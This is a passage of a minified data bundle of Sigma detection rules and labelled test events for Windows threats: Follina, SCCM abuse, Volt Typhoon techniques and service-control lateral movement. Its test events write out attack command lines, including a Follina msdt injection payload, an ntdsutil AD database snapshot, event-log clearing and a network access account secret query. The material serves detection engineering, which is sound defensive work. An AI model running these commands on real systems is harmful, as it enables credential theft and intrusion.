`}],defender:[{tutorial:!1,exercise:!1,asks:!0,defaulted:!1,fails:[],section:{id:`two-processes-per-row`,text:`Two processes per row`},title:`Follina msdt launch`,rule:`title: Follina msdt launch
logsource:
  product: windows
  category: process_creation
detection:
  msdt:
    - Image|endswith: '\\msdt.exe'
    - OriginalFileName: msdt.exe
  follina:
    CommandLine|contains: 'IT_BrowseForFile='
  condition: msdt and follina
`,pipelines:[],filters:[],targets:[`kusto@microsoft_xdr`],events:`[
  {"_expect": true, "_note": "Word launches msdt with a Follina style path traversal payload", "Image": "C:\\\\Windows\\\\System32\\\\msdt.exe", "OriginalFileName": "msdt.exe", "CommandLine": "msdt.exe ms-msdt:/id PCWDiagnostic /skip force /param \\"IT_RebrowseForFile=? IT_LaunchMethod=ContextMenu IT_BrowseForFile=/../../$(calc).exe\\"", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE"},
  {"_expect": true, "_note": "The Windows script host launches msdt with the same Follina payload", "Image": "C:\\\\Windows\\\\System32\\\\msdt.exe", "OriginalFileName": "msdt.exe", "CommandLine": "msdt.exe ms-msdt:/id PCWDiagnostic /skip force /param \\"IT_RebrowseForFile=? IT_LaunchMethod=ContextMenu IT_BrowseForFile=/../../$(calc).exe\\"", "ParentImage": "C:\\\\Windows\\\\System32\\\\wscript.exe"},
  {"_expect": false, "_note": "A user opens an invoice document in Word from Explorer", "Image": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "OriginalFileName": "WinWord.exe", "CommandLine": "\\"WINWORD.EXE\\" /n \\"C:\\\\Users\\\\alice\\\\Documents\\\\invoice.docx\\"", "ParentImage": "C:\\\\Windows\\\\explorer.exe"},
  {"_expect": false, "_note": "A user starts the network troubleshooter from Explorer", "Image": "C:\\\\Windows\\\\System32\\\\msdt.exe", "OriginalFileName": "msdt.exe", "CommandLine": "msdt.exe -id NetworkDiagnosticsWeb", "ParentImage": "C:\\\\Windows\\\\explorer.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`accounts-and-logon-ids`,text:`Accounts and logon IDs`},title:`Elevated system shell`,rule:`title: Elevated system shell
logsource:
  product: windows
  category: process_creation
detection:
  selection_shell:
    Image|endswith:
      - '\\powershell.exe'
      - '\\pwsh.exe'
      - '\\cmd.exe'
  selection_user:
    User|contains:
      - 'AUTHORI'
      - 'AUTORI'
    LogonId: '0x3e7'
  filter_main_svchost:
    ParentImage|endswith: '\\svchost.exe'
  condition: all of selection_* and not filter_main_svchost
`,pipelines:[],filters:[],targets:[`kusto@microsoft_xdr`],events:`[
  {"_expect": true, "_note": "The service control manager starts a cmd shell running as SYSTEM", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "User": "NT AUTHORITY\\\\SYSTEM", "LogonId": "0x3e7", "ParentImage": "C:\\\\Windows\\\\System32\\\\services.exe"},
  {"_expect": false, "_note": "A logged-on user opens a cmd shell from Explorer", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "User": "CONTOSO\\\\alice", "LogonId": "0x4c2a1", "ParentImage": "C:\\\\Windows\\\\explorer.exe"},
  {"_expect": false, "_note": "A Windows service host starts cmd as SYSTEM", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "User": "NT AUTHORITY\\\\SYSTEM", "LogonId": "0x3e7", "ParentImage": "C:\\\\Windows\\\\System32\\\\svchost.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`no-eventid`,text:`No EventID`},title:`Failed network logons`,rule:`title: Failed network logons
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
    LogonType: 3
  condition: selection
`,pipelines:[],filters:[],targets:[`kusto@microsoft_xdr`,`kusto@azure_monitor`]},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[`kusto@microsoft_xdr`],section:{id:`deviceevents`,text:`DeviceEvents`},title:`PsExec service pipe`,rule:`title: PsExec service pipe
logsource:
  product: windows
  service: sysmon
detection:
  selection:
    EventID: 17
    PipeName|contains: '\\PSEXESVC'
  condition: selection
`,pipelines:[],filters:[],targets:[`kusto@microsoft_xdr`],events:`[
  {"_expect": true, "_note": "PsExec creates its stdin named pipe on host WS01", "EventID": 17, "PipeName": "\\\\PSEXESVC-WS01-4412-stdin"},
  {"_expect": false, "_note": "A Microsoft antimalware process creates its own named pipe", "EventID": 17, "PipeName": "\\\\MSSE-1234-server"}
]
`},{tutorial:!1,exercise:!1,asks:!0,defaulted:!1,fails:[],section:{id:`case-and-operators`,text:`Case and operators`},title:`Exchange UM worker spawning a process`,rule:`title: Exchange UM worker spawning a process
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith: '\\UMWorkerProcess.exe'
  filter:
    Image|endswith:
      - '\\wermgr.exe'
      - '\\WerFault.exe'
  condition: selection and not filter
level: high
`,pipelines:[],filters:[],targets:[`kusto@microsoft_xdr`,`splunk`,`esql`],events:`[
  {"_expect": true, "_note": "The Exchange UM worker spawns cmd to run whoami, a web shell sign", "ParentImage": "C:\\\\Program Files\\\\Microsoft\\\\Exchange Server\\\\V15\\\\Bin\\\\UMWorkerProcess.exe", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c whoami"},
  {"_expect": true, "_note": "The Exchange UM worker, logged in uppercase, spawns hidden PowerShell", "ParentImage": "C:\\\\Program Files\\\\Microsoft\\\\Exchange Server\\\\V15\\\\Bin\\\\UMWORKERPROCESS.EXE", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell -nop -w hidden"},
  {"_expect": false, "_note": "The Exchange UM worker starts Windows Error Reporting after a crash", "ParentImage": "C:\\\\Program Files\\\\Microsoft\\\\Exchange Server\\\\V15\\\\Bin\\\\UMWorkerProcess.exe", "Image": "C:\\\\Windows\\\\System32\\\\WerFault.exe", "CommandLine": "WerFault.exe -u -p 4120"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`promote`,text:`Promote`},title:`Certutil download`,rule:`title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
`,pipelines:[{yaml:`name: Defender custom detection rule
priority: 100
allowed_backends:
  - kusto
transformations:
  - id: defender_fields
    type: field_name_mapping
    mapping:
      Image: FolderPath
      OriginalFileName: ProcessVersionInfoOriginalFileName
      CommandLine: ProcessCommandLine
postprocessing:
  - id: defender_custom_detection
    type: simple_template
    template: |-
      DeviceProcessEvents
      | where {query}
      | project Timestamp, DeviceId, ReportId, DeviceName, AccountName, FolderPath, ProcessCommandLine
`}],filters:[],targets:[`kusto`]}],"advanced/sccm-abuse":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Site server accounts log on from another workstation`,rule:`title: Site server accounts log on from another workstation
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4624
    LogonType: 3
    TargetUserName:
      - 'CM01$'
      - 'svc-cmpush'
  filter_site_server:
    WorkstationName: 'CM01'
  condition: selection and not filter_site_server
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Relayed site server account keeps the name CM01", "EventID": 4624, "LogonType": 3, "TargetUserName": "CM01$", "WorkstationName": "CM01", "IpAddress": "203.0.113.50", "AuthenticationPackageName": "NTLM"},
  {"_expect": true, "_note": "Relayed client push account", "EventID": 4624, "LogonType": 3, "TargetUserName": "svc-cmpush", "WorkstationName": "-", "IpAddress": "203.0.113.50", "AuthenticationPackageName": "NTLM"},
  {"_expect": false, "_note": "Site server pushes the client to a new laptop", "EventID": 4624, "LogonType": 3, "TargetUserName": "svc-cmpush", "WorkstationName": "CM01", "IpAddress": "192.0.2.20", "AuthenticationPackageName": "NTLM"},
  {"_expect": false, "_note": "Site server reaches the site database with Kerberos", "EventID": 4624, "LogonType": 3, "TargetUserName": "CM01$", "WorkstationName": "-", "IpAddress": "192.0.2.20", "AuthenticationPackageName": "Kerberos"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Site server accounts log on from a new address`,rule:`title: Site server accounts log on from a new address
id: 3f6d2a91-8c47-4b0e-a5d2-7e19c4b86f05
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4624
    LogonType: 3
    TargetUserName:
      - 'CM01$'
      - 'svc-cmpush'
  condition: selection
level: high
`,pipelines:[],filters:[`title: Configuration Manager site server addresses
logsource:
  product: windows
  service: security
filter:
  rules:
    - 3f6d2a91-8c47-4b0e-a5d2-7e19c4b86f05 # Site server accounts log on from a new address
  selection:
    IpAddress:
      - '192.0.2.20' # CM01, primary site server
      - '192.0.2.21' # CM02, distribution point
      - '::1' # CM01 connecting to itself
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Relayed site server account keeps the name CM01", "EventID": 4624, "LogonType": 3, "TargetUserName": "CM01$", "WorkstationName": "CM01", "IpAddress": "203.0.113.50", "AuthenticationPackageName": "NTLM"},
  {"_expect": true, "_note": "Relayed client push account", "EventID": 4624, "LogonType": 3, "TargetUserName": "svc-cmpush", "WorkstationName": "-", "IpAddress": "203.0.113.50", "AuthenticationPackageName": "NTLM"},
  {"_expect": false, "_note": "Site server pushes the client to a new laptop", "EventID": 4624, "LogonType": 3, "TargetUserName": "svc-cmpush", "WorkstationName": "CM01", "IpAddress": "192.0.2.20", "AuthenticationPackageName": "NTLM"},
  {"_expect": false, "_note": "Site server reaches the site database with Kerberos", "EventID": 4624, "LogonType": 3, "TargetUserName": "CM01$", "WorkstationName": "-", "IpAddress": "192.0.2.20", "AuthenticationPackageName": "Kerberos"},
  {"_expect": false, "_note": "Distribution point role install from the secondary server", "EventID": 4624, "LogonType": 3, "TargetUserName": "CM01$", "WorkstationName": "CM02", "IpAddress": "192.0.2.21", "AuthenticationPackageName": "Kerberos"},
  {"_expect": false, "_note": "The site server connects to its own share", "EventID": 4624, "LogonType": 3, "TargetUserName": "CM01$", "WorkstationName": "-", "IpAddress": "::1", "AuthenticationPackageName": "Kerberos"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`deployments-from-a-share`,text:`Deployments from a share`},title:`Configuration Manager runs a program from a network share`,rule:`title: Configuration Manager runs a program from a network share
id: 8b2e4c17-5d9a-4f63-b0e8-2a7c91d4e356
logsource:
  product: windows
  category: process_creation
detection:
  selection_parent:
    ParentImage|endswith:
      - '\\CCM\\CcmExec.exe'
      - '\\CCM\\Ccm32BitLauncher.exe'
  selection_unc:
    - Image|startswith: '\\\\\\\\'
    - CommandLine|contains: ' \\\\\\\\'
    - CommandLine|startswith: '"\\\\\\\\'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Application deployment points at the attacker's share", "ParentImage": "C:\\\\Windows\\\\CCM\\\\CcmExec.exe", "Image": "\\\\\\\\files.example.com\\\\drop\\\\update.exe", "CommandLine": "\\"\\\\\\\\files.example.com\\\\drop\\\\update.exe\\""},
  {"_expect": true, "_note": "Install command wraps a share path in cmd", "ParentImage": "C:\\\\Windows\\\\CCM\\\\Ccm32BitLauncher.exe", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "cmd.exe /c \\\\\\\\files.example.com\\\\drop\\\\agent.exe"},
  {"_expect": false, "_note": "Normal application install from the client cache", "ParentImage": "C:\\\\Windows\\\\CCM\\\\Ccm32BitLauncher.exe", "Image": "C:\\\\Windows\\\\System32\\\\msiexec.exe", "CommandLine": "msiexec /i \\"C:\\\\Windows\\\\ccmcache\\\\3f\\\\VPNClient.msi\\" /qn"},
  {"_expect": false, "_note": "Run Scripts job from the console", "ParentImage": "C:\\\\Windows\\\\CCM\\\\CcmExec.exe", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "powershell.exe -NoProfile -ExecutionPolicy Bypass -File \\"C:\\\\Windows\\\\CCM\\\\ScriptStore\\\\5D1F0A.ps1\\""}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`policy-secrets-on-the-client`,text:`Policy secrets on the client`},title:`Network access account read from the client`,rule:`title: Network access account read from the client
logsource:
  product: windows
  category: ps_script
detection:
  selection:
    ScriptBlockText|contains:
      - 'CCM_NetworkAccessAccount'
      - 'NetworkAccessPassword'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`log_scale@crowdstrike_falcon`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "SpecterOps' check for the NAA in WMI", "EventID": 4104, "ScriptBlockText": "Get-WmiObject -namespace \\"root\\\\ccm\\\\policy\\\\Machine\\\\ActualConfig\\" -class \\"CCM_NetworkAccessAccount\\""},
  {"_expect": false, "_note": "Help desk checks the client version", "EventID": 4104, "ScriptBlockText": "Get-WmiObject -Namespace root\\\\ccm -Class SMS_Client"}
]
`}],"advanced/volt-typhoon":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Built-in admin tool on a domain controller`,rule:`title: Built-in admin tool on a domain controller
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith:
      - '\\ntdsutil.exe'
      - '\\netsh.exe'
      - '\\wmic.exe'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "IFM snapshot in short notation", "Computer": "DC01.contoso.com", "User": "CONTOSO\\\\adm-jlee", "Image": "C:\\\\Windows\\\\System32\\\\ntdsutil.exe", "OriginalFileName": "ntdsutil.exe", "CommandLine": "ntdsutil \\"ac i ntds\\" i \\"c full C:\\\\Windows\\\\Temp\\\\pss\\" q q"},
  {"_expect": true, "_note": "Port proxy to an internal web server", "Computer": "DC01.contoso.com", "User": "CONTOSO\\\\adm-jlee", "Image": "C:\\\\Windows\\\\System32\\\\netsh.exe", "OriginalFileName": "netsh.exe", "CommandLine": "netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=9999 connectaddress=192.0.2.20 connectport=8443"},
  {"_expect": true, "_note": "PowerShell search for logons", "Computer": "DC01.contoso.com", "User": "CONTOSO\\\\adm-jlee", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "CommandLine": "powershell -c \\"Get-EventLog security -instanceid 4624 -newest 200\\""},
  {"_expect": false, "_note": "Admin checks the firewall profiles", "Computer": "DC02.contoso.com", "User": "CONTOSO\\\\adm-mpatel", "Image": "C:\\\\Windows\\\\System32\\\\netsh.exe", "OriginalFileName": "netsh.exe", "CommandLine": "netsh advfirewall show allprofiles"},
  {"_expect": false, "_note": "Configuration Manager client schedule", "Computer": "DC02.contoso.com", "User": "NT AUTHORITY\\\\SYSTEM", "Image": "C:\\\\Windows\\\\System32\\\\wbem\\\\WMIC.exe", "OriginalFileName": "wmic.exe", "CommandLine": "wmic /namespace:\\\\\\\\root\\\\ccm path sms_client call TriggerSchedule \\"{00000000-0000-0000-0000-000000000021}\\""}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`ntdsutil install-from-media snapshot`,rule:`title: ntdsutil install-from-media snapshot
id: 3f6a2c10-7b4e-4d2a-9c51-8e0d1b7a4f01
name: vt_ntds_ifm
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\ntdsutil.exe'
    - OriginalFileName: 'ntdsutil.exe'
  selection_cli:
    CommandLine|contains:
      - 'ifm'
      - 'c full'
      - 'create full'
  condition: all of selection_*
level: informational
---
title: netsh port proxy change
id: 3f6a2c10-7b4e-4d2a-9c51-8e0d1b7a4f02
name: vt_portproxy
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\netsh.exe'
    - OriginalFileName: 'netsh.exe'
  selection_cli:
    CommandLine|contains:
      - 'portproxy'
      - ' i p '
  condition: all of selection_*
level: informational
---
title: WMIC disk or process discovery
id: 3f6a2c10-7b4e-4d2a-9c51-8e0d1b7a4f03
name: vt_wmic_discovery
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\WMIC.exe'
    - OriginalFileName: 'wmic.exe'
  selection_cli:
    CommandLine|contains:
      - 'logicaldisk'
      - ' volume'
      - 'process call create'
      - '/node:'
  condition: all of selection_*
level: informational
---
title: Security log searched for logons
id: 3f6a2c10-7b4e-4d2a-9c51-8e0d1b7a4f04
name: vt_logon_search
logsource:
  product: windows
  category: process_creation
detection:
  selection_ps:
    CommandLine|contains|all:
      - 'Get-EventLog'
      - 'security'
  selection_wevtutil:
    CommandLine|contains|all:
      - 'wevtutil'
      - ' qe '
      - 'security'
  condition: 1 of selection_*
level: informational
---
title: Event log cleared from the command line
id: 3f6a2c10-7b4e-4d2a-9c51-8e0d1b7a4f05
name: vt_log_clear
logsource:
  product: windows
  category: process_creation
detection:
  selection_wevtutil:
    CommandLine|contains|all:
      - 'wevtutil'
      - ' cl '
  selection_ps:
    CommandLine|contains: 'Clear-EventLog'
  condition: 1 of selection_*
level: informational
---
title: Rare built-in tools on one host and account
name: vt_lotl_combination
correlation:
  type: value_count
  rules:
    - vt_ntds_ifm
    - vt_portproxy
    - vt_wmic_discovery
    - vt_logon_search
    - vt_log_clear
  group-by:
    - Computer
    - User
  timespan: 24h
  condition:
    field: event_type
    gte: 3
level: high
`,pipelines:[],filters:[`title: Nightly AD backup with IFM
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 3f6a2c10-7b4e-4d2a-9c51-8e0d1b7a4f01 # ntdsutil install-from-media snapshot
  selection:
    User: 'CONTOSO\\svc-adbackup'
    CommandLine|contains: ' D:\\IFMBackup\\'
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`log_scale@crowdstrike_falcon`,`sqlite`],events:`[
  {"_expect": true, "_note": "IFM snapshot in short notation", "Computer": "DC01.contoso.com", "User": "CONTOSO\\\\adm-jlee", "Image": "C:\\\\Windows\\\\System32\\\\ntdsutil.exe", "OriginalFileName": "ntdsutil.exe", "CommandLine": "ntdsutil \\"ac i ntds\\" i \\"c full C:\\\\Windows\\\\Temp\\\\pss\\" q q"},
  {"_expect": true, "_note": "Port proxy in short notation", "Computer": "DC01.contoso.com", "User": "CONTOSO\\\\adm-jlee", "Image": "C:\\\\Windows\\\\System32\\\\netsh.exe", "OriginalFileName": "netsh.exe", "CommandLine": "netsh i p a v l=9999 listena=0.0.0.0 connectp=8443 c=192.0.2.20"},
  {"_expect": true, "_note": "PowerShell search for logons", "Computer": "DC01.contoso.com", "User": "CONTOSO\\\\adm-jlee", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "OriginalFileName": "PowerShell.EXE", "CommandLine": "powershell -c \\"Get-EventLog security -instanceid 4624 -newest 200\\""},
  {"_expect": true, "_note": "Clears the PowerShell log afterwards", "Computer": "DC01.contoso.com", "User": "CONTOSO\\\\adm-jlee", "Image": "C:\\\\Windows\\\\System32\\\\wevtutil.exe", "OriginalFileName": "wevtutil.exe", "CommandLine": "wevtutil cl \\"Windows PowerShell\\""},
  {"_expect": true, "_note": "Admin disk check, one habit, counted", "Computer": "DC02.contoso.com", "User": "CONTOSO\\\\adm-mpatel", "Image": "C:\\\\Windows\\\\System32\\\\wbem\\\\WMIC.exe", "OriginalFileName": "wmic.exe", "CommandLine": "wmic logicaldisk get caption,freespace,size"},
  {"_expect": false, "_note": "Nightly AD backup, filtered", "Computer": "DC02.contoso.com", "User": "CONTOSO\\\\svc-adbackup", "Image": "C:\\\\Windows\\\\System32\\\\ntdsutil.exe", "OriginalFileName": "ntdsutil.exe", "CommandLine": "ntdsutil \\"activate instance ntds\\" ifm \\"create sysvol full D:\\\\IFMBackup\\\\nightly\\" quit quit"},
  {"_expect": false, "_note": "Admin checks the firewall profiles", "Computer": "DC02.contoso.com", "User": "CONTOSO\\\\adm-mpatel", "Image": "C:\\\\Windows\\\\System32\\\\netsh.exe", "OriginalFileName": "netsh.exe", "CommandLine": "netsh advfirewall show allprofiles"}
]
`,replay:`[
  {"note": "Three of the habits from one account, two hours apart", "alert": true, "every": "2h", "events": [
    {"Computer": "DC01.contoso.com", "User": "CONTOSO\\\\adm-jlee", "Image": "C:\\\\Windows\\\\System32\\\\netsh.exe", "CommandLine": "netsh i p a v l=9999 listena=0.0.0.0 connectp=8443 c=192.0.2.20"},
    {"Computer": "DC01.contoso.com", "User": "CONTOSO\\\\adm-jlee", "Image": "C:\\\\Windows\\\\System32\\\\ntdsutil.exe", "CommandLine": "ntdsutil \\"ac i ntds\\" i \\"c full C:\\\\Windows\\\\Temp\\\\pss\\" q q"},
    {"Computer": "DC01.contoso.com", "User": "CONTOSO\\\\adm-jlee", "Image": "C:\\\\Windows\\\\System32\\\\wevtutil.exe", "CommandLine": "wevtutil cl \\"Windows PowerShell\\""}
  ]},
  {"note": "An admin checks disks all day, which is one habit", "alert": false, "every": "30m", "events": [
    {"_times": 16, "Computer": "DC01.contoso.com", "User": "CONTOSO\\\\adm-mpatel", "Image": "C:\\\\Windows\\\\System32\\\\wbem\\\\WMIC.exe", "CommandLine": "wmic logicaldisk get caption,freespace,size"}
  ]},
  {"note": "The same three habits spread over three days", "alert": false, "every": "30h", "events": [
    {"Computer": "DC01.contoso.com", "User": "CONTOSO\\\\adm-jlee", "Image": "C:\\\\Windows\\\\System32\\\\netsh.exe", "CommandLine": "netsh i p a v l=9999 listena=0.0.0.0 connectp=8443 c=192.0.2.20"},
    {"Computer": "DC01.contoso.com", "User": "CONTOSO\\\\adm-jlee", "Image": "C:\\\\Windows\\\\System32\\\\ntdsutil.exe", "CommandLine": "ntdsutil \\"ac i ntds\\" i \\"c full C:\\\\Windows\\\\Temp\\\\pss\\" q q"},
    {"Computer": "DC01.contoso.com", "User": "CONTOSO\\\\adm-jlee", "Image": "C:\\\\Windows\\\\System32\\\\wevtutil.exe", "CommandLine": "wevtutil cl \\"Windows PowerShell\\""}
  ]}
]
`}],"advanced/ntsvcs-lateral-movement":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Remote Service Activity via SVCCTL Named Pipe`,rule:`title: Remote Service Activity via SVCCTL Named Pipe
id: 586a8d6b-6bfe-4ad9-9d78-888cd2fe50c3
status: test
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 5145
    ShareName: '\\\\\\\\\\*\\\\IPC$'
    RelativeTargetName: svcctl
    AccessList|contains: 'WriteData'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Impacket psexec opens svcctl from 198.51.100.23", "EventID": 5145, "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "svcctl", "AccessList": "ReadData (or ListDirectory) WriteData (or AddFile) AppendData (or AddSubdirectory or CreatePipeInstance)", "IpAddress": "198.51.100.23", "SubjectUserName": "jsmith"},
  {"_expect": true, "_note": "The custom client opens ntsvcs from 198.51.100.23", "EventID": 5145, "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "ntsvcs", "AccessList": "ReadData (or ListDirectory) WriteData (or AddFile) AppendData (or AddSubdirectory or CreatePipeInstance)", "IpAddress": "198.51.100.23", "SubjectUserName": "jsmith"},
  {"_expect": false, "_note": "A workstation reads the server service pipe to list shares", "EventID": 5145, "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "srvsvc", "AccessList": "ReadData (or ListDirectory) WriteData (or AddFile)", "IpAddress": "203.0.113.10", "SubjectUserName": "alice"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Remote write to the service control pipe or its alias`,rule:`title: Remote write to the service control pipe or its alias
id: 2c7e9a41-5d3b-4f86-b1a0-8e6d4c2f7a93
status: experimental
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 5145
    ShareName: '\\\\\\\\\\*\\\\IPC$'
    RelativeTargetName:
      - svcctl
      - ntsvcs
    AccessList|contains: 'WriteData'
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Impacket psexec opens svcctl from 198.51.100.23", "EventID": 5145, "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "svcctl", "AccessList": "ReadData (or ListDirectory) WriteData (or AddFile) AppendData (or AddSubdirectory or CreatePipeInstance)", "IpAddress": "198.51.100.23", "SubjectUserName": "jsmith"},
  {"_expect": true, "_note": "The custom client opens ntsvcs from 198.51.100.23", "EventID": 5145, "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "ntsvcs", "AccessList": "ReadData (or ListDirectory) WriteData (or AddFile) AppendData (or AddSubdirectory or CreatePipeInstance)", "IpAddress": "198.51.100.23", "SubjectUserName": "jsmith"},
  {"_expect": false, "_note": "A workstation reads the server service pipe to list shares", "EventID": 5145, "ShareName": "\\\\\\\\*\\\\IPC$", "RelativeTargetName": "srvsvc", "AccessList": "ReadData (or ListDirectory) WriteData (or AddFile)", "IpAddress": "203.0.113.10", "SubjectUserName": "alice"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`matching-the-rpc-interface`,text:`Matching the RPC interface`},title:`Service created over the network from any pipe`,rule:`title: Service created over the network from any pipe
id: 9b4f1e27-6a8c-4d35-a2e9-3c7d5b1f8e46
status: experimental
logsource:
  product: zeek
  service: dce_rpc
detection:
  selection:
    endpoint: svcctl
    operation:
      - CreateServiceA
      - CreateServiceW
  condition: selection
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_zeek_beats`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "The custom client calls RCreateServiceA", "id.orig_h": "198.51.100.23", "id.resp_h": "203.0.113.40", "endpoint": "svcctl", "operation": "CreateServiceA"},
  {"_expect": false, "_note": "A monitoring tool queries service status", "id.orig_h": "203.0.113.5", "id.resp_h": "203.0.113.40", "endpoint": "svcctl", "operation": "QueryServiceStatus"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`service-binaries-in-user-folders`,text:`Service binaries in user folders`},title:`Service binary in a user or shared data folder`,rule:`title: Service binary in a user or shared data folder
id: 4e8a2d63-1f7b-4c94-b5e0-7a3c9d1e6f28
status: experimental
logsource:
  product: windows
  service: system
detection:
  selection:
    Provider_Name: 'Service Control Manager'
    EventID: 7045
    ImagePath|contains:
      - ':\\Users\\'
      - ':\\ProgramData\\'
      - ':\\PerfLogs\\'
      - '\\Temp\\'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "The renamed payload runs as a service from the administrator's profile", "Provider_Name": "Service Control Manager", "EventID": 7045, "ServiceName": "WinRTService", "ImagePath": "C:\\\\Users\\\\Administrator\\\\checkupdate.exe", "AccountName": "LocalSystem"},
  {"_expect": false, "_note": "An agent installs its service under Program Files", "Provider_Name": "Service Control Manager", "EventID": 7045, "ServiceName": "ContosoAgent", "ImagePath": "\\"C:\\\\Program Files\\\\Contoso\\\\Agent\\\\agent.exe\\"", "AccountName": "LocalSystem"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`renames-by-wmi`,text:`Renames by WMI`},title:`WMI renames a file to an executable`,rule:`title: WMI renames a file to an executable
id: 7d1c5f38-2e9a-4b67-a3d4-6f8e2b9c1a57
status: experimental
logsource:
  product: windows
  category: file_rename
detection:
  selection:
    Image|endswith: '\\WmiPrvSE.exe'
    TargetFilename|endswith:
      - '.exe'
      - '.dll'
      - '.sys'
  filter_main_exe:
    SourceFilename|endswith:
      - '.exe'
      - '.dll'
      - '.sys'
  condition: selection and not filter_main_exe
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "CIM_DataFile.Rename turns the staged file into an executable", "Image": "C:\\\\Windows\\\\System32\\\\wbem\\\\WmiPrvSE.exe", "SourceFilename": "C:\\\\Users\\\\Administrator\\\\WinRTService.abc", "TargetFilename": "C:\\\\Users\\\\Administrator\\\\checkupdate.exe"},
